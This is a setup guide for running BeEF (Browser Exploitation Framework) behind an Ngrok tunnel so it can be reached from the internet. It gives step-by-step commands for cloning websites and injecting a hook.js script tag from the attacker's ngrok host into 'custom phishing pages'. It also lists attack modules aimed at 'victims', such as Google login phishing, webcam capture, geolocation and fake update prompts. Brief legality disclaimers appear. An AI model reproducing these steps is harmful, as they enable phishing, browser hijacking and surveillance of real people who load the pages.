# 🧠 BeEF Installation & Configuration Guide

*Documented by: Lav Chaudhary*  
*Purpose: Comprehensive setup guide for BeEF (Browser Exploitation Framework) with Ngrok tunneling for external access.*

---

## 🆘 Need Help?

If you encounter any issues during the installation process:

1. **Watch the Step-by-Step Video Tutorial**:  
   I've created a detailed video guide covering every step of this process:  
   🔗 [**BeEF + Ngrok Complete Setup Tutorial**](https://youtu.be/MbywlkfTAN4?si=Kkz4kQB0ZV8KmDVw)

2. **Still Having Issues?**  
   If the video doesn't resolve your problem, please contact me through:  
   - **GitHub Profile Contact Section**  
   - **YouTube Comments** on the tutorial video

---

## 📋 Table of Contents
- [Need Help?](#need-help)
- [Prerequisites](#prerequisites)
- [Installation](#installation)
- [Ngrok Configuration](#ngrok-configuration)
- [BeEF Configuration](#beef-configuration)
- [Custom Phishing Pages](#custom-phishing-pages)
- [Common Issues & Solutions](#common-issues--solutions)
- [Useful Commands](#useful-commands)

---

## 🛠 Prerequisites

- Kali Linux or penetration testing distribution
- Ngrok account and authentication token
- Basic terminal/command line knowledge
- Ruby environment

---

## 📥 Installation

### 1. Clone BeEF Repository
```bash
git clone https://github.com/beefproject/beef
cd beef
```

### 2. Install Dependencies
```bash
./install
```

*💡 Tip: If you face any issues during installation, refer to the [video tutorial](https://youtu.be/MbywlkfTAN4?si=Kkz4kQB0ZV8KmDVw) for visual guidance*

---

## 🌐 Ngrok Configuration

### 1. Authenticate Ngrok
```bash
ngrok authtoken YOUR_AUTH_TOKEN_HERE
```

### 2. Start Ngrok Tunnel
```bash
ngrok http 3000
```

*Note: Copy the generated HTTPS forwarding URL (e.g., `https://abc123-xyz.ngrok-free.app`)*

---

## ⚙️ BeEF Configuration

### 1. Edit Configuration File
```bash
nano config.yaml
```

### 2. Update Public Configuration
```yaml
public:
  host: "your-ngrok-subdomain.ngrok-free.app"
  port: "443"
  https: true
```

### 3. Update Credentials (Recommended)
```yaml
beef:
  credentials:
    user: "beef"
    passwd: "your_secure_password_here"
```

### 4. Update Permitted UI Subnet (Optional)
```yaml
permitted_ui_subnet: ["0.0.0.0/0"]
```

---

## 🚀 Running BeEF

### Start BeEF Service
```bash
./beef
```

### Access Points
- **Local UI**: `http://127.0.0.1:3000/ui/panel`
- **Public UI**: `https://your-ngrok-subdomain.ngrok-free.app/ui/panel`
- **Hook URL**: `https://your-ngrok-subdomain.ngrok-free.app/hook.js`

---

## 🎣 Custom Phishing Pages

### Method 1: Using Default Demos
Access built-in demo pages:
```
https://your-ngrok-subdomain.ngrok-free.app/demos/butcher/index.html
```

### Method 2: Custom Website Integration

#### 1. Navigate to Web Cloner Directory
```bash
cd beef/extensions/social_engineering/web_cloner/site/
```

#### 2. Replace Default Content
```bash
rm -rf *
cp -r /path/to/your/website/* .
```

#### 3. Inject BeEF Hook
Add this to your `index.html` inside the `<head>` section:
```html
<script src="https://your-ngrok-subdomain.ngrok-free.app/hook.js"></script>
```

#### 4. Access Your Page
```
https://your-ngrok-subdomain.ngrok-free.app/
```

---

## ❗ Common Issues & Solutions

| Issue | Solution |
|-------|----------|
| Hook not appearing in BeEF UI | Check browser console for errors, disable ad blockers |
| Cannot login to BeEF panel remotely | Verify `public.host` in config.yaml and permitted UI subnet |
| Ngrok URL changed | Update hook URL in custom pages and config.yaml |
| Mixed content warnings | Ensure all URLs use HTTPS |
| CORS issues | Serve pages from BeEF's internal web server |
| Installation errors | Watch the [video tutorial](https://youtu.be/MbywlkfTAN4?si=Kkz4kQB0ZV8KmDVw) for visual guidance |

---

## 💡 Useful BeEF Commands

| Command | Function |
|---------|----------|
| `Redirect Browser` | Redirect victim to specified URL |
| `Fake Flash Update` | Social engineering fake update prompt |
| `Google Phishing` | Clone Google login page |
| `Get Geolocation` | Retrieve victim's location data |
| `Clipboard Attack` | Manipulate clipboard content |
| `Webcam Capture` | Attempt webcam access |

---

## 🔒 Security Notes

- Always use HTTPS to avoid browser security warnings
- Regularly update BeEF for latest features and security patches
- Use strong credentials for BeEF panel
- Be aware of legal implications - only use on systems you own or have permission to test

---

## 📝 Quick Reference

1. **Start Ngrok**: `ngrok http 3000`
2. **Update Config**: Edit `config.yaml` with Ngrok URL
3. **Start BeEF**: `./beef`
4. **Inject Hook**: Add hook.js to your pages
5. **Monitor**: Access BeEF panel at provided URLs

---

## 🎯 Summary

This guide provides a complete setup for BeEF with external access via Ngrok, enabling red teamers to conduct browser exploitation tests across networks. Remember to always obtain proper authorization before conducting any security testing.

### Still Need Help?
- 📺 **Video Tutorial**: [BeEF + Ngrok Complete Setup](https://youtu.be/MbywlkfTAN4?si=Kkz4kQB0ZV8KmDVw)
- 📧 **Contact**: GitHub profile contact section
- 💬 **Comments**: YouTube video comments section

*Last updated: $(date)*